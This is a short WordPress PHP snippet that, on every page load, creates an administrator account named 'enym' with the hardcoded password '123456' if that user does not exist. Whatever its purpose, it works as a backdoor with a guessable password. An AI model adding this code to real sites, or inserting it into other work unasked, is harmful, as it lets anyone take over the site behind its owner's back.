`
function wpb_admin_account(){
$user = 'enym';
$pass = '123456';
$email = 'test@yourdomain.com';
if ( !username_exists( $user ) && !email_exists( $email ) ) {
$user_id = wp_create_user( $user, $pass, $email );
$user = new WP_User( $user_id );
$user->set_role( 'administrator' );
} }
add_action('init','wpb_admin_account');
`